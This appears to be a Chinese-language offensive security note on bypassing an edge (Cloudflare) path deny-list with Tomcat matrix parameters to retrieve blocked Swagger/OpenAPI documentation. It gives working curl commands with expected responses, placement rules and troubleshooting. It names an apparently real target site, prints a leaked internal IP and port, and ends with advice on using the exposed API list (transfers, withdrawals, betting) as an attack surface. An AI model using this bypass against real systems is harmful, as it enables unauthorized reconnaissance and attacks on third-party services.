# Tomcat 矩阵参数（;param）绕过边缘路径 deny-list → 取回被拦的 Swagger / OpenAPI

## 1. 适用面与判据

目标形态：`Cloudflare 前置 → 前端静态层 → Spring Boot/Tomcat`，context-path 形如 `/<app>`。

被判为"边缘 deny-list 拦截"的三个特征（必须同时成立才谈绕过）：

1. 敏感路径返回 **404 且 `content-length: 0`** 的空响应（真 404 通常带 HTML/JSON 体）；
2. 同站其它任意业务路径正常出内容（说明不是全站挂）；
3. 响应头里 **没有应用侧特征**（无 HSTS、无 `vary: Origin`、无后端 Server 头），像是边缘直接 short-circuit。

实测被拦清单（b.cc `/ruoyi-pankou`）：`/v3/api-docs`、`/v2/api-docs`、`/swagger-ui/index.html`、`/doc.html`、`/swagger-resources`、`/v3/api-docs/swagger-config` 全部 `404 + content-length:0`。

## 2. 原理

边缘按**路径段锚定**匹配，例如 `/v3/api-docs(/|$)`、`/swagger-ui/`。
Tomcat 会把路径参数（matrix parameter）`;xxx` 剥离后再做 servlet 映射。

```
边缘看到的 URI                     边缘规则判定      Tomcat 实际解析        结果
/v3/api-docs;.yaml                不匹配(段非结束)   /v3/api-docs           命中 handler ✅
/swagger-ui;.x/index.html         不匹配(前缀不同)   /swagger-ui/index.html 命中静态资源 ✅
/v3/api-docs/swagger-config       匹配 → 拦          -                     404/cl0 ❌
/v3/api-docs;.yaml/swagger-config 不匹配             /v3/api-docs/swagger-config  ✅
```

## 3. 复现（只读 GET，零凭据）

```bash
T=https://<TARGET>; CTX=/<context-path>

# ---- 0) 基线对照：证明被拦 ----
curl -sk --path-as-is --noproxy '*' -D - -o /dev/null "$T$CTX/v3/api-docs"
# 期望 HTTP/2 404, content-length: 0

curl -sk --path-as-is --noproxy '*' -D - -o /dev/null "$T$CTX/swagger-ui/index.html"
# 期望 HTTP/2 404, content-length: 0

# ---- 1) 绕过：矩阵参数加在被拦的"路径段"末尾 ----
curl -sk --path-as-is --noproxy '*' -D - "$T$CTX/v3/api-docs;.yaml" | head -c 300
# 期望 200 application/json, 16003B
# {"openapi":"3.0.1","info":{"title":"系统模块接口文档"...

curl -sk --path-as-is --noproxy '*' -D - "$T$CTX/swagger-ui;.x/index.html" | head -c 300
# 期望 200 text/html, 734B, <title>Swagger UI</title>

curl -sk --path-as-is --noproxy '*' -D - "$T$CTX/v3/api-docs;.yaml/swagger-config"
# 期望 200, 160B
# {"configUrl":"/v3/api-docs/swagger-config",
#  "oauth2RedirectUrl":"http://10.182.0.36:9203/swagger-ui/oauth2-redirect.html",
#  "url":"/v3/api-docs","validatorUrl":""}
#           ↑ 内网实例 host:port 直接泄露（本例 10.182.0.36:9203）
```

## 4. 位置规则（本次实测关键增量）

| 被拦规则类型 | 正确放矩阵参数的位置 | 错误位置 |
|---|---|---|
| 目录型 `/swagger-ui/` | `/swagger-ui;.x/index.html` ✅ | `/swagger-ui/index.html;.x` ❌（边缘规则已命中前缀） |
| 精确型 `/v3/api-docs` | `/v3/api-docs;.yaml` ✅ | — |
| 精确型 + 子路径 | `/v3/api-docs;.yaml/swagger-config` ✅ | — |

后缀取值本身不影响：`;.yaml` / `;.x` / `;.ico` / `;.txt` 均可。
但**不要用 `.js/.css/.png/.jpg/.gif`**：边缘虽跳过规则，这类请求会被静态处理器接管，回 SPA 兜底或 404，触不到后端。

## 5. 判据与假阳性排除

- 200 且正文首字符 `{` 并能 `json.load` → 成立；
- 必须带随机 cache-buster 复测一遍（`?cb=<rand>`），确认响应头 `cf-cache-status: DYNAMIC`，否则可能只是 CDN 缓存了旧的成功响应；
- 同一条路径的 404/cl0 与 200 大体积正文成对出现，才算对照成立。

## 6. 常见失败原因

1. **漏了 `--path-as-is`**（最常见）：curl 会自己把 `;param` 归一化掉，必然假阴性；
2. **漏了 `--noproxy '*'`**：本机代理/fake-ip 返回代理页，造出假 200 或假 404；
3. 规则是**裸子串匹配**：如 actuator 一类，连 `/xactuator` 都被空 404 拦，`;.ext` 无效；
4. 后端不是 Tomcat（未开启矩阵参数解析），剥不掉 `;param`；
5. 用了静态后缀被静态处理器接走（见 §4）。

## 7. 拿到的东西怎么用

- `/v3/api-docs`：全量 OpenAPI（本例 16003B，约 52 个业务接口：转账 `zzgl/add`、提现 `withdraw/add`、下注 `betting/add`、会员 `pkuser/getInfo`，含 EncryptedRequest 信封定义与 apikey 参数），可直接当攻击面清单；
- `/swagger-ui/index.html`：可直接交互的文档 UI（在线发请求），用于手工验证参数；
- `/swagger-config`：常带 `oauth2RedirectUrl`，泄露内网实例 `host:port`，作为内网拓扑线索（本次未对内网做任何探测）；
- 注意基线影响：部分站 `/v3/api-docs.yaml` 本就匿名公开，此时本漏洞的增量价值是"边缘安全控制可被通用手法整体绕过"，而不是首次暴露文档。